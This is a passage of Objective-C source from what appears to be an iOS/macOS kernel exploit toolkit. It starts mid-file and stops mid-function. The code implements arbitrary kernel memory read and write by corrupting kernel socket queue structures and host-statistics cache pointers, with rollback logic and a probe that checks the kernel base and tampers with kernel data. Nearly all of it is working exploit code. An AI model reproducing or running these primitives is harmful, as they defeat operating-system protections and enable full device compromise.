- (BOOL)socketCarrierWriteAtAddress:(uint64_t)address
                              input:(const void *)input
                               size:(size_t)size
                              error:(NSError **)error {
    if (!_socketCarrierActive || !_socketCarrierANEStopped ||
        _socketCarrierFaulted || _socketCarrierQueueRestored ||
        !input || size == 0 ||
        size > kObservedWriteBufferLimit) {
        return [self fail:@"stable socket write has no ready carrier or exceeds 1 MiB"
                         code:92 error:error];
    }
    uint64_t end = 0;
    if (!IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !IsCanonicalKernelAddress(end)) {
        return [self fail:@"stable socket write range is invalid"
                         code:92 error:error];
    }
    NSMutableData *baseline = [NSMutableData dataWithLength:size];
    if (!baseline || ![self socketCarrierReadAtAddress:address
                                               output:baseline.mutableBytes
                                                 size:size error:error]) return NO;
    const uint8_t *source = input;
    size_t attempted = 0;
    NSError *operationError = nil;
    while (attempted < size) {
        uint64_t cursor = address + attempted;
        size_t pageLeft = kKernelPageSize - (cursor & (kKernelPageSize - 1));
        size_t amount = MIN(size - attempted, MIN((size_t)8, pageLeft));
        size_t offset = attempted;
        attempted += amount;
        if (![self socketCarrierStoreChunkAtAddress:cursor
                                               input:source + offset
                                                size:amount
                                               error:&operationError]) break;
        uint8_t observed[8] = {0};
        if (![self socketCarrierReadAtAddress:cursor output:observed
                                        size:amount error:&operationError] ||
            memcmp(observed, source + offset, amount) != 0) {
            if (!operationError) {
                operationError = [NSError errorWithDomain:KRWErrorDomain
                    code:92 userInfo:@{NSLocalizedDescriptionKey:
                        @"stable socket write readback differed"}];
            }
            break;
        }
    }
    if (attempted == size && !operationError) return YES;

    BOOL restored = YES;
    while (attempted) {
        uint64_t last = address + attempted - 1;
        size_t pageUsed = (last & (kKernelPageSize - 1)) + 1;
        size_t amount = MIN(attempted, MIN((size_t)8, pageUsed));
        size_t offset = attempted - amount;
        NSError *restoreError = nil;
        if (![self socketCarrierStoreChunkAtAddress:address + offset
                                               input:(uint8_t *)baseline.bytes + offset
                                                size:amount error:&restoreError]) {
            restored = NO;
        } else {
            uint8_t observed[8] = {0};
            if (![self socketCarrierReadAtAddress:address + offset
                                           output:observed size:amount
                                            error:&restoreError] ||
                memcmp(observed, (uint8_t *)baseline.bytes + offset,
                       amount) != 0) restored = NO;
        }
        attempted = offset;
    }
    if (!restored) _socketCarrierFaulted = YES;
    return [self fail:[NSString stringWithFormat:
        @"stable socket write failed (%@); rollback=%@",
        operationError.localizedDescription ?: @"unknown",
        restored ? @"PASS" : @"FAIL"] code:92 error:error];
}

- (BOOL)closeStableSocketCarrierWithError:(NSError **)error {
    if (!_socketCarrierActive) return YES;
    // The queue must have zero data bytes and no app-page links before the
    // kernel closes the socket or the app releases its locked 16 KiB page.
    // This final send restores the six saved queue words, then the kernel's
    // 48-byte count update returns the receive count to zero.
    if (!_socketCarrierQueueRestored) {
        KRWSocketMessageHeader *message =
            (KRWSocketMessageHeader *)((uint8_t *)_socketCarrierPage + 0x100);
        uint64_t finalQueue[6];
        memcpy(finalQueue, _socketCarrierSavedQueue, sizeof(finalQueue));
        finalQueue[0] = (_socketCarrierSavedQueue[0] &
            UINT64_C(0xffffffff00000000)) |
            (uint32_t)(0U - (uint32_t)sizeof(finalQueue));
        message->data = _socketCarrierSocket + 0x70;
        message->extentData = _socketCarrierSocket + 0x70;
        message->extentSize = sizeof(finalQueue);
        message->length = 0;
        __sync_synchronize();
        if (send(_socketCarrierFDs[0], finalQueue, sizeof(finalQueue),
                 MSG_DONTWAIT) != sizeof(finalQueue)) {
            return [self fail:@"stable socket queue restore send failed; carrier retained"
                             code:93 error:error];
        }
        uint8_t unused = 0;
        if (recv(_socketCarrierFDs[1], &unused, 1, MSG_DONTWAIT) != -1 ||
            (errno != EAGAIN && errno != EWOULDBLOCK)) {
            return [self fail:@"stable socket queue is not empty; carrier retained"
                             code:93 error:error];
        }
        _socketCarrierQueueRestored = YES;
    }

    // Both receive-limit getters take the socket's normal kernel path.
    // Their original values and an empty receive result verify that the
    // queue still works after its count and links were restored.
    if (_socketCarrierFDs[1] >= 0) {
        int highWater = 0, lowWater = 0;
        socklen_t highSize = sizeof(highWater);
        socklen_t lowSize = sizeof(lowWater);
        if (getsockopt(_socketCarrierFDs[1], SOL_SOCKET, SO_RCVBUF,
                       &highWater, &highSize) != 0 ||
            getsockopt(_socketCarrierFDs[1], SOL_SOCKET, SO_RCVLOWAT,
                       &lowWater, &lowSize) != 0 ||
            highSize != sizeof(highWater) || lowSize != sizeof(lowWater) ||
            highWater != (int)(_socketCarrierSavedQueue[0] >> 32) ||
            lowWater != (int)(_socketCarrierSavedQueue[2] >> 32)) {
            return [self fail:@"stable socket receive limits did not restore; carrier retained"
                             code:93 error:error];
        }
    }

    // A failed resource release stays recorded so a later DEINIT can retry
    // without sending another 48 bytes into the already restored queue.
    NSMutableArray<NSString *> *releaseErrors = [NSMutableArray array];
    for (unsigned index = 0; index < 2; ++index) {
        if (_socketCarrierFDs[index] < 0) continue;
        if (close(_socketCarrierFDs[index]) == 0 || errno == EBADF) {
            _socketCarrierFDs[index] = -1;
        } else {
            [releaseErrors addObject:[NSString stringWithFormat:
                @"close fd %u errno=%d", index, errno]];
        }
    }
    if (_socketCarrierFDs[0] < 0 && _socketCarrierFDs[1] < 0 &&
        _socketCarrierPage) {
        if (munlock(_socketCarrierPage, kKernelPageSize) != 0) {
            [releaseErrors addObject:[NSString stringWithFormat:
                @"munlock errno=%d", errno]];
        }
        if (munmap(_socketCarrierPage, kKernelPageSize) == 0) {
            _socketCarrierPage = NULL;
        } else {
            [releaseErrors addObject:[NSString stringWithFormat:
                @"munmap errno=%d", errno]];
        }
    }
    unsigned closedCount = (_socketCarrierFDs[0] < 0) +
        (_socketCarrierFDs[1] < 0);
    BOOL pageReleased = _socketCarrierPage == NULL;
    BOOL retained = closedCount != 2 || !pageReleased;
    if (!retained) {
        _socketCarrierAlias = 0;
        _socketCarrierSocket = 0;
        memset(_socketCarrierSavedQueue, 0,
               sizeof(_socketCarrierSavedQueue));
        _socketCarrierActive = NO;
        _socketCarrierQueueRestored = NO;
        _socketCarrierANEStopped = NO;
        _socketCarrierFaulted = NO;
    }
    if (releaseErrors.count || retained) {
        return [self fail:[NSString stringWithFormat:
            @"stable socket release failed: %@; fds_closed=%u page_released=%d retained=%d",
            [releaseErrors componentsJoinedByString:@", "], closedCount,
            pageReleased, retained] code:93 error:error];
    }
    [self emit:[NSString stringWithFormat:
        @"SOCKET_MBUF_CARRIER DEINIT PASS queue_restored=1 mutex_poisoned=0 fds_closed=2 page_released=1 retained=0 reads=%llu writes=%llu",
        (unsigned long long)_socketCarrierReadCalls,
        (unsigned long long)_socketCarrierWriteCalls]];
    return YES;
}

- (BOOL)runBulkProbeWithError:(NSError **)error {
    if (_bulkReadSessionActive) {
        return [self fail:@"bulk probe requires no pre-existing session"
                         code:88 error:error];
    }
    uint64_t totalStart = mach_absolute_time();
    uint64_t phaseStart = totalStart;
    if (![self beginBulkReadSessionWithError:error]) return NO;
    uint64_t beginMs = ElapsedMilliseconds(phaseStart);

    NSError *operationError = nil;
    BOOL operationOK = YES;
    const size_t windowSize = self.bulkReadWindowSize;
    uint8_t first[16] = {0};
    uint8_t second[16] = {0};
    uint8_t repeated[16] = {0};
    uint64_t firstMs = 0;
    uint64_t nextMs = 0;
    uint64_t repeatMs = 0;
    uint64_t qwordMs = 0;
    uint64_t bufferMs = 0;

    phaseStart = mach_absolute_time();
    operationOK = windowSize == sizeof(first) &&
        [self bulkReadAtAddress:self.runtimeKernelBase output:first
                           size:windowSize error:&operationError];
    firstMs = ElapsedMilliseconds(phaseStart);
    phaseStart = mach_absolute_time();
    operationOK = operationOK &&
        [self bulkReadAtAddress:self.runtimeKernelBase + windowSize
                         output:second size:windowSize error:&operationError];
    nextMs = ElapsedMilliseconds(phaseStart);
    phaseStart = mach_absolute_time();
    operationOK = operationOK &&
        [self bulkReadAtAddress:self.runtimeKernelBase + windowSize
                         output:repeated size:windowSize
                          error:&operationError];
    repeatMs = ElapsedMilliseconds(phaseStart);
    uint32_t magic = 0;
    memcpy(&magic, first, sizeof(magic));
    operationOK = operationOK && magic == UINT32_C(0xfeedfacf) &&
        memcmp(second, repeated, windowSize) == 0;
    if (!operationOK && !operationError) {
        operationError = [NSError errorWithDomain:KRWErrorDomain code:88
            userInfo:@{NSLocalizedDescriptionKey:
                @"bulk read proof mismatch"}];
    }

    uint64_t target = 0;
    uint64_t targetEnd = 0;
    uint64_t scratchEnd = 0;
    if (__builtin_add_overflow(self.scratchAddress, kKernelDataProofOffset,
                               &target) ||
        __builtin_add_overflow(target, kKernelDataProofSpan, &targetEnd) ||
        __builtin_add_overflow(self.scratchAddress, _profile->scratchSize,
                               &scratchEnd) ||
        targetEnd > scratchEnd) {
        operationOK = NO;
        operationError = [NSError errorWithDomain:KRWErrorDomain code:88
            userInfo:@{NSLocalizedDescriptionKey:
                @"bulk write proof scratch invariant failed"}];
    }

    uint64_t baseline = 0;
    BOOL markerWritten = NO;
    BOOL markerVerified = NO;
    BOOL markerRestored = NO;
    if (operationOK) {
        operationOK = [self bulkReadAtAddress:target output:&baseline
                                          size:sizeof(baseline)
                                         error:&operationError];
    }
    const uint64_t marker = baseline ^ UINT64_C(0x6b72772d66617374);
    phaseStart = mach_absolute_time();
    if (operationOK) {
        markerWritten = [self observedWrite64AtAddress:target value:marker
                                                 error:&operationError];
        uint64_t observedMarker = 0;
        markerVerified = markerWritten &&
            [self bulkReadAtAddress:target output:&observedMarker
                               size:sizeof(observedMarker)
                              error:&operationError] &&
            observedMarker == marker;
        NSError *restoreError = nil;
        BOOL restoreIssued = markerWritten &&
            [self observedWrite64AtAddress:target value:baseline
                                     error:&restoreError];
        uint64_t restoredValue = UINT64_MAX;
        markerRestored = restoreIssued &&
            [self bulkReadAtAddress:target output:&restoredValue
                               size:sizeof(restoredValue)
                              error:&restoreError] &&
            restoredValue == baseline;
        if ((!markerVerified || !markerRestored) && !operationError) {
            operationError = restoreError ?: [NSError
                errorWithDomain:KRWErrorDomain code:88
                userInfo:@{NSLocalizedDescriptionKey:
                    @"bulk qword proof verification failed"}];
        }
        operationOK = markerVerified && markerRestored;
    }
    qwordMs = ElapsedMilliseconds(phaseStart);

    NSMutableData *bufferBaseline =
        [NSMutableData dataWithLength:kKernelDataProofSpan];
    NSMutableData *bufferExpected = nil;
    BOOL bufferVerified = NO;
    BOOL bufferRestored = NO;
    phaseStart = mach_absolute_time();
    if (operationOK) {
        operationOK = [self bulkReadAtAddress:target
                                       output:bufferBaseline.mutableBytes
                                         size:bufferBaseline.length
                                        error:&operationError];
    }
    if (operationOK) {
        uint8_t payload[19] = {0};
        const uint8_t *baselineBytes = bufferBaseline.bytes;
        for (NSUInteger i = 0; i < sizeof(payload); ++i) {
            payload[i] = baselineBytes[3 + i] ^ (uint8_t)(0x41U + i);
        }
        bufferExpected = [bufferBaseline mutableCopy];
        memcpy((uint8_t *)bufferExpected.mutableBytes + 3, payload,
               sizeof(payload));
        BOOL bufferWritten = [self observedWriteBufferAtAddress:target + 3
                                                          input:payload
                                                           size:sizeof(payload)
                                                          error:&operationError];
        NSMutableData *observed =
            [NSMutableData dataWithLength:kKernelDataProofSpan];
        bufferVerified = bufferWritten &&
            [self bulkReadAtAddress:target output:observed.mutableBytes
                               size:observed.length error:&operationError] &&
            [observed isEqualToData:bufferExpected];

        NSError *restoreError = nil;
        BOOL restoreIssued = [self observedWriteBufferAtAddress:target
                                                           input:bufferBaseline.bytes
                                                            size:bufferBaseline.length
                                                           error:&restoreError];
        NSMutableData *restored =
            [NSMutableData dataWithLength:kKernelDataProofSpan];
        bufferRestored = restoreIssued &&
            [self bulkReadAtAddress:target output:restored.mutableBytes
                               size:restored.length error:&restoreError] &&
            [restored isEqualToData:bufferBaseline];
        if (!bufferRestored) {
            // Strong cleanup contract for the probe: try each baseline qword
            // again, then prove the complete scratch span before teardown.
            const uint64_t *baselineWords = bufferBaseline.bytes;
            BOOL recoveryWrites = YES;
            for (NSUInteger i = 0;
                 i < kKernelDataProofSpan / sizeof(uint64_t); ++i) {
                NSError *oneError = nil;
                if (![self observedWrite64AtAddress:
                        target + i * sizeof(uint64_t)
                                              value:baselineWords[i]
                                              error:&oneError]) {
                    recoveryWrites = NO;
                    if (!restoreError) restoreError = oneError;
                }
            }
            bufferRestored = recoveryWrites &&
                [self bulkReadAtAddress:target output:restored.mutableBytes
                                   size:restored.length error:&restoreError] &&
                [restored isEqualToData:bufferBaseline];
        }
        if ((!bufferVerified || !bufferRestored) && !operationError) {
            operationError = restoreError ?: [NSError
                errorWithDomain:KRWErrorDomain code:88
                userInfo:@{NSLocalizedDescriptionKey:
                    @"bulk buffer proof verification failed"}];
        }
        operationOK = bufferVerified && bufferRestored;
    }
    bufferMs = ElapsedMilliseconds(phaseStart);

    phaseStart = mach_absolute_time();
    NSError *endError = nil;
    BOOL ended = [self endBulkReadSessionWithError:&endError];
    uint64_t endMs = ElapsedMilliseconds(phaseStart);
    if (!ended) {
        if (error) *error = endError;
        return NO;
    }
    if (!operationOK) {
        return [self fail:[NSString stringWithFormat:
            @"bulk probe failed after safe teardown: %@",
            operationError.localizedDescription ?: @"verification mismatch"]
                         code:88 error:error];
    }

    [self emit:[NSString stringWithFormat:
        @"KBULK PROBE PASS magic=0x%08x repeated=1 qword_write=1 qword_restore=1 buffer_write=1 buffer_restore=1 begin_ms=%llu first_read_ms=%llu next_read_ms=%llu repeat_read_ms=%llu qword_ms=%llu buffer_ms=%llu end_ms=%llu total_ms=%llu",
        magic, beginMs, firstMs, nextMs, repeatMs, qwordMs, bufferMs,
        endMs, ElapsedMilliseconds(totalStart)]];
    return YES;
}

- (BOOL)endBulkReadSessionWithError:(NSError **)error {
    if (!_bulkReadSessionActive) return YES;

    if (!_bulkReadAckReady) {
        // A begin that failed before the acknowledgement cache was ready
        // leaves the session half configured, and the ordered restore path
        // below cannot run without an acknowledged session.  Restore the
        // primary data pointer directly and drop the session so every later
        // read falls back to the sealed path instead of failing forever.
        NSError *directError = nil;
        BOOL directRestore = NO;
        if (UsesComposedExactWrite(_profile) && _profile->zeroMapCount == 1) {
            directRestore = [self bootstrapWrite64AtAddress:
                _bulkReadControl + 0x18
                                                   value:_bulkReadOriginalData
                                                   error:&directError];
        } else {
            directRestore = [self write64MaxAtAddress:
                _bulkReadControl + 0x18
                                               value:_bulkReadOriginalData
                                               error:&directError];
        }
        _bulkReadSessionActive = NO;
        _bulkReadAckReady = NO;
        _bulkReadPointerUncertain = NO;
        _bulkReadAckPointerUncertain = NO;
        if (_bulkReadBufferedLogging) {
            _bulkReadBufferedLogging = NO;
            [_transport endBufferedJournal];
        }
        if (!directRestore) {
            return [self fail:[NSString stringWithFormat:
                @"bulk partial-session restore failed: %@",
                directError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
        }
        [self emit:@"KBULK END partial=1 pointer_restored=1 ack_ready=0"];
        return YES;
    }

    BOOL result = [self performBulkReadSessionTeardownWithError:error];
    if (!result) {
        // Even when an ordered restore step failed, stop routing reads
        // through the half torn down cache.
        _bulkReadSessionActive = NO;
        _bulkReadAckReady = NO;
        if (_bulkReadBufferedLogging) {
            _bulkReadBufferedLogging = NO;
            [_transport endBufferedJournal];
        }
    }
    return result;
}

- (BOOL)performBulkReadSessionTeardownWithError:(NSError **)error {
    if (!_bulkReadSessionActive) return YES;

    NSError *restoreError = nil;
    BOOL restored = [self setBulkReadDataPointer:_bulkReadOriginalData
                                      forceExact:_bulkReadPointerUncertain
                                           phase:@"restore"
                                           error:&restoreError];
    if (!restored) {
        return [self fail:[NSString stringWithFormat:
            @"bulk data-pointer restore failed: %@",
            restoreError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }

    BOOL ackRestored = YES;
    KRWModelLoadResult *ackRestoreZero = nil;
    KRWModelLoadResult *ackRestoreMax = nil;
    if (_bulkReadAckPointerUncertain ||
        _bulkReadAckCurrentData != _bulkReadAckOriginalData) {
        const BOOL monotonic = !_bulkReadAckPointerUncertain &&
            _bulkReadAckOriginalData > _bulkReadAckCurrentData;
        _bulkReadAckPointerUncertain = YES;
        if (monotonic) {
            ackRestored = [self write64MaxAtAddress:
                _bulkReadAckControl + 0x18
                                                value:_bulkReadAckOriginalData
                                           loadResult:&ackRestoreMax
                                                error:&restoreError];
            if (ackRestored && _profile->zeroMapCount == 2) {
                // This cache cannot acknowledge its own pointer. Only H18's
                // asynchronous carrier needs the measured visibility bound.
                usleep(1200 * 1000);
            }
        } else if (UsesComposedExactWrite(_profile) &&
                   _profile->zeroMapCount == 1) {
            ackRestored = [self bootstrapWrite64AtAddress:
                _bulkReadAckControl + 0x18
                                                   value:_bulkReadAckOriginalData
                                          zeroLoadResult:&ackRestoreZero
                                           maxLoadResult:&ackRestoreMax
                                                   error:&restoreError];
        } else {
            ackRestored = [self write64AtAddress:_bulkReadAckControl + 0x18
                                           value:_bulkReadAckOriginalData
                                           error:&restoreError];
        }
        if (ackRestored) {
            _bulkReadAckCurrentData = _bulkReadAckOriginalData;
            _bulkReadAckPointerUncertain = NO;
            [self releaseObservedLoadResult:ackRestoreZero
                                      phase:@"ack-restore-zero"];
            [self releaseObservedLoadResult:ackRestoreMax
                                      phase:@"ack-restore-max"];
        }
    }
    if (!ackRestored) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-pointer restore failed: %@",
            restoreError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }

    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    KRWModelLoadResult *ackCurrentResult = nil;
    KRWModelLoadResult *ackLastResult = nil;
    NSError *ackCurrentError = nil;
    NSError *ackLastError = nil;
    BOOL resetAckCurrent = [self zero64AtAddress:_bulkReadAckControl + 8
                                      loadResult:&ackCurrentResult
                                           error:&ackCurrentError];
    BOOL resetAckLast = resetAckCurrent &&
        [self zero64AtAddress:_bulkReadAckControl
                   loadResult:&ackLastResult error:&ackLastError];
    if (!resetAckLast) {
        NSError *cause = ackCurrentError ?: ackLastError;
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache rearm failed: %@",
            cause.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }
    NSData *ackRearmed = HostStatisticsCacheCopy(
        _profile->bulkReadAckFlavor, _profile->bulkReadAckCount, 1,
        &hostReturn, &hostCount);
    if (!ackRearmed ||
        ackRearmed.length !=
            (size_t)_profile->bulkReadAckCount * sizeof(uint32_t)) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache refresh failed kr=0x%x count=%u",
            hostReturn, hostCount] code:86 error:error];
    }
    [self releaseObservedLoadResult:ackCurrentResult
                              phase:@"ack-rearm-current"];
    [self releaseObservedLoadResult:ackLastResult
                              phase:@"ack-rearm-last"];

    KRWModelLoadResult *currentResult = nil;
    KRWModelLoadResult *lastResult = nil;
    NSError *currentError = nil;
    NSError *lastError = nil;
    BOOL resetCurrent = [self zero64AtAddress:_bulkReadControl + 8
                                   loadResult:&currentResult
                                        error:&currentError];
    BOOL resetLast = resetCurrent &&
        [self zero64AtAddress:_bulkReadControl
                   loadResult:&lastResult error:&lastError];
    if (!resetLast) {
        NSError *cause = currentError ?: lastError;
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache rearm failed: %@",
            cause.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }
    NSData *rearmed = HostStatisticsCacheCopy(
        _profile->bulkReadFlavor, _profile->bulkReadCount, 1,
        &hostReturn, &hostCount);
    if (!rearmed || rearmed.length != self.bulkReadWindowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache refresh failed kr=0x%x count=%u",
            hostReturn, hostCount] code:86 error:error];
    }
    [self releaseObservedLoadResult:currentResult
                              phase:@"primary-rearm-current"];
    [self releaseObservedLoadResult:lastResult
                              phase:@"primary-rearm-last"];

    NSUInteger windows = _bulkReadWindowCount;
    uint64_t elapsed = ElapsedMilliseconds(_bulkReadSessionStartTicks);
    _bulkReadSessionActive = NO;
    _bulkReadControl = 0;
    _bulkReadOriginalData = 0;
    _bulkReadCurrentData = 0;
    _bulkReadPointerUncertain = NO;
    _bulkReadAckControl = 0;
    _bulkReadAckOriginalData = 0;
    _bulkReadAckCurrentData = 0;
    _bulkReadAckPointerUncertain = NO;
    _bulkReadAckReady = NO;
    _bulkReadWindowCount = 0;
    _bulkReadPointerPollCount = 0;
    _bulkReadValuePollCount = 0;
    _bulkReadSessionStartTicks = 0;
    _bulkReadBufferedLogging = NO;
    [_transport endBufferedJournal];
    [self emit:[NSString stringWithFormat:
        @"KBULK END windows=%lu pointer_restored=1 ack_restored=1 controls_rearmed=1 elapsed_ms=%llu",
        (unsigned long)windows, elapsed]];
    [self flushTranscriptDurably];
    return YES;
}

#pragma mark - Buffer API and proof

- (BOOL)cleanReadAtAddress:(uint64_t)address
                    output:(void *)output
                      size:(size_t)size
                     error:(NSError **)error {
    if (size == 0) return YES;
    uint64_t cleanReadStart = mach_absolute_time();
    uint64_t end = 0;
    if (!output || !IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !IsCanonicalKernelAddress(end)) {
        return [self fail:@"clean read received an invalid kernel range"
                         code:63 error:error];
    }

    // Compose arbitrary buffers from the fixed HOST_VM_INFO64 copyout relay.
    // Each qword read exact-restores the relay before returning; the caller's
    // target is never modified.
    uint8_t *destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    uint64_t firstWord = address & ~7ULL;
    uint64_t lastWord = end & ~7ULL;
    NSUInteger wordCount = (NSUInteger)(((lastWord - firstWord) >> 3) + 1);
    NSUInteger wordIndex = 0;
    [self emit:[NSString stringWithFormat:
        @"CLEAN_READ PLAN address=%@ size=0x%zx first=%@ last=%@ qwords=%lu",
        Hex64(address), size, Hex64(firstWord), Hex64(lastWord),
        (unsigned long)wordCount]];
    while (remaining != 0) {
        uint64_t wordAddress = cursor & ~7ULL;
        uint64_t word = 0;
        [self emit:[NSString stringWithFormat:
            @"CLEAN_READ PROGRESS current=%lu total=%lu pointer=%@ elapsed_ms=%llu",
            (unsigned long)(wordIndex + 1), (unsigned long)wordCount,
            Hex64(wordAddress), ElapsedMilliseconds(cleanReadStart)]];
        if (![self read64AtAddress:wordAddress value:&word error:error]) {
            return NO;
        }
        size_t wordOffset = (size_t)(cursor - wordAddress);
        size_t available = sizeof(word) - wordOffset;
        size_t amount = remaining < available ? remaining : available;
        memcpy(destination, (const uint8_t *)&word + wordOffset, amount);
        destination += amount;
        cursor += amount;
        remaining -= amount;
        ++wordIndex;
    }
    [self emit:[NSString stringWithFormat:
        @"CLEAN_READ PASS address=%@ size=0x%zx primitive=ane_fixed_copyout_qword target_mutation=0 relay_restored=1 qwords=%lu elapsed_ms=%llu",
        Hex64(address), size, (unsigned long)wordCount,
        ElapsedMilliseconds(cleanReadStart)]];
    return YES;
}

- (BOOL)cleanWriteAtAddress:(uint64_t)address
                      input:(const void *)input
                       size:(size_t)size
                      error:(NSError **)error {
    if (size == 0) return YES;
    if (!(self.capabilities & KRWCapabilityArbitraryMappedWrite)) {
        return [self fail:
            @"clean write is unavailable without a sealed arbitrary-write carrier"
                         code:71 error:error];
    }
    uint64_t cleanWriteStart = mach_absolute_time();
    uint64_t last = 0;
    if (!input || !IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &last) ||
        !IsCanonicalKernelAddress(last)) {
        return [self fail:@"clean write received an invalid kernel range"
                         code:71 error:error];
    }

    // Snapshot every aligned qword touched by the request and merge only the
    // caller's bytes. Eight-byte stores cannot cross a 16 KiB page boundary.
    uint64_t shadowStart = address & ~7ULL;
    uint64_t shadowLast = last & ~7ULL;
    uint64_t wordCount64 = ((shadowLast - shadowStart) >> 3) + 1;
    if (wordCount64 > NSUIntegerMax / sizeof(uint64_t)) {
        return [self fail:@"clean write shadow is too large" code:73 error:error];
    }
    NSUInteger wordCount = (NSUInteger)wordCount64;
    NSUInteger shadowLength = wordCount * sizeof(uint64_t);
    NSMutableData *original = [NSMutableData dataWithLength:shadowLength];
    NSMutableData *desired = [NSMutableData dataWithLength:shadowLength];
    uint64_t *originalWords = original.mutableBytes;
    uint64_t *desiredWords = desired.mutableBytes;
    [self emit:[NSString stringWithFormat:
        @"CLEAN_WRITE PLAN address=%@ size=0x%zx envelope=%@+0x%zx qwords=%lu",
        Hex64(address), size, Hex64(shadowStart), shadowLength,
        (unsigned long)wordCount]];
    for (NSUInteger index = 0; index < wordCount; ++index) {
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        [self emit:[NSString stringWithFormat:
            @"CLEAN_WRITE PROGRESS phase=snapshot current=%lu total=%lu pointer=%@ elapsed_ms=%llu",
            (unsigned long)(index + 1), (unsigned long)wordCount,
            Hex64(wordAddress), ElapsedMilliseconds(cleanWriteStart)]];
        if (![self read64AtAddress:wordAddress
                             value:&originalWords[index]
                             error:error]) {
            return NO;
        }
        desiredWords[index] = originalWords[index];
    }
    NSUInteger payloadOffset = (NSUInteger)(address - shadowStart);
    memcpy((uint8_t *)desired.mutableBytes + payloadOffset, input, size);
    NSUInteger changedCount = 0;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (desiredWords[index] != originalWords[index]) ++changedCount;
    }
    [self emit:[NSString stringWithFormat:
        @"CLEAN_WRITE MUTATION target=%@ changed=%lu qwords=%lu elapsed_ms=%llu",
        Hex64(address), (unsigned long)changedCount, (unsigned long)wordCount,
        ElapsedMilliseconds(cleanWriteStart)]];

    NSMutableIndexSet *attempted = [NSMutableIndexSet indexSet];
    NSError *operationError = nil;
    BOOL operationOK = YES;
    NSUInteger changedIndex = 0;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (desiredWords[index] == originalWords[index]) continue;
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        ++changedIndex;
        [self emit:[NSString stringWithFormat:
            @"CLEAN_WRITE PROGRESS phase=store current=%lu total=%lu pointer=%@ value=%@ elapsed_ms=%llu",
            (unsigned long)changedIndex, (unsigned long)changedCount,
            Hex64(wordAddress), Hex64(desiredWords[index]),
            ElapsedMilliseconds(cleanWriteStart)]];
        [attempted addIndex:index];
        if (![self write64ExactAtAddress:wordAddress
                                   value:desiredWords[index]
                                   error:&operationError]) {
            operationOK = NO;
            break;
        }
        uint64_t observed = 0;
        [self emit:[NSString stringWithFormat:
            @"CLEAN_WRITE PROGRESS phase=verify current=%lu total=%lu pointer=%@ elapsed_ms=%llu",
            (unsigned long)changedIndex, (unsigned long)changedCount,
            Hex64(wordAddress), ElapsedMilliseconds(cleanWriteStart)]];
        if (![self read64AtAddress:wordAddress value:&observed
                             error:&operationError] ||
            observed != desiredWords[index]) {
            if (!operationError) {
                operationError = [NSError errorWithDomain:KRWErrorDomain
                    code:74 userInfo:@{NSLocalizedDescriptionKey:
                        @"exact qword verification mismatch"}];
            }
            operationOK = NO;
            break;
        }
        [self emit:[NSString stringWithFormat:
            @"CLEAN_WRITE PROGRESS phase=verified current=%lu total=%lu pointer=%@ observed=%@ elapsed_ms=%llu",
            (unsigned long)changedIndex, (unsigned long)changedCount,
            Hex64(wordAddress), Hex64(observed),
            ElapsedMilliseconds(cleanWriteStart)]];
    }

    if (!operationOK) {
        NSError *rollbackError = nil;
        BOOL rolledBack = YES;
        NSUInteger index = attempted.lastIndex;
        NSUInteger rollbackIndex = 0;
        while (index != NSNotFound) {
            uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
            ++rollbackIndex;
            [self emit:[NSString stringWithFormat:
                @"CLEAN_WRITE PROGRESS phase=rollback current=%lu total=%lu pointer=%@ elapsed_ms=%llu",
                (unsigned long)rollbackIndex,
                (unsigned long)attempted.count, Hex64(wordAddress),
                ElapsedMilliseconds(cleanWriteStart)]];
            NSError *oneError = nil;
            BOOL issued = [self write64ExactAtAddress:wordAddress
                                                value:originalWords[index]
                                                error:&oneError];
            uint64_t observed = 0;
            BOOL verified = issued &&
                [self read64AtAddress:wordAddress value:&observed
                                error:&oneError] &&
                observed == originalWords[index];
            if (!verified) {
                rolledBack = NO;
                if (!rollbackError) rollbackError = oneError;
            }
            index = [attempted indexLessThanIndex:index];
        }
        return [self fail:[NSString stringWithFormat:
            @"clean write failed (%@); rollback=%@%@",
            operationError.localizedDescription ?: @"unknown",
            rolledBack ? @"PASS" : @"FAIL",
            rollbackError ? [NSString stringWithFormat:@" (%@)",
                rollbackError.localizedDescription] : @""]
                         code:75 error:error];
    }
    NSString *writeRoute = UsesComposedExactWrite(_profile) ?
        ComposedExactWriteRoute(_profile) : @"direct_exact";
    [self emit:[NSString stringWithFormat:
        @"CLEAN_WRITE PASS address=%@ size=0x%zx envelope=%@+0x%zx qwords=%lu changed=%lu neighbors_restored=1 route=%@ transient_target_zero=%d elapsed_ms=%llu",
        Hex64(address), size, Hex64(shadowStart), shadowLength,
        (unsigned long)wordCount, (unsigned long)changedCount,
        writeRoute,
        (self.capabilities & KRWCapabilityTransientZeroWrite) != 0,
        ElapsedMilliseconds(cleanWriteStart)]];
    return YES;
}

- (BOOL)publicReadAtAddress:(uint64_t)address
                     output:(void *)output
                       size:(size_t)size
                      error:(NSError **)error {
    int status = krw_kreadbuf(address, output, size);
    if (status == KRWStatusOK) return YES;
    if (error) {
        NSString *message = krw_last_error();
        *error = [NSError errorWithDomain:KRWErrorDomain code:status
            userInfo:@{NSLocalizedDescriptionKey:
                message.length ? message : @"public kreadbuf failed"}];
    }
    return NO;
}

- (BOOL)publicWriteAtAddress:(uint64_t)address
                       input:(const void *)input
                        size:(size_t)size
                       error:(NSError **)error {
    int status = krw_kwritebuf(address, input, size);
